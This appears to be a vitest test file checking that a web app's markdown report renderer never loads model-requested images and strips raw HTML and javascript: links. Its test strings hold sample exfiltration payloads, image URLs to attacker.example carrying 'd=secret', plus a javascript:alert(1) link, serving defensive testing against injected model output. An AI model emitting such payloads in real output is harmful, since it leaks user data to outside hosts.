import { createRequire } from "node:module";
import { describe, expect, it } from "vitest";
import ReportMarkdown from "../../apps/web/src/components/report/ReportMarkdown.js";

const require = createRequire(new URL("../../apps/web/package.json", import.meta.url));
const { createElement } = require("react") as typeof import("react");
const { renderToStaticMarkup } = require("react-dom/server") as typeof import("react-dom/server");
const render = (content: string) => renderToStaticMarkup(createElement(ReportMarkdown, { content }));

describe("rendered reports", () => {
  it("never load an image the model asked for", () => {
    const html = render("Intro ![chart](https://attacker.example/p.png?d=secret) and [![x](https://attacker.example/q.png)](https://example.com)\n\n![r][ref]\n\n[ref]: https://attacker.example/r.png");
    expect(html).not.toMatch(/<img/i);
    expect(html).toContain("[Image not loaded: chart, https://attacker.example/p.png?d=secret]");
  });

  it("does not run raw HTML or script links", () => {
    const html = render('<img src="https://attacker.example/x.png">\n\n[go](javascript:alert(1))');
    expect(html).not.toMatch(/<img/i);
    expect(html).not.toContain('href="javascript:');
  });
});
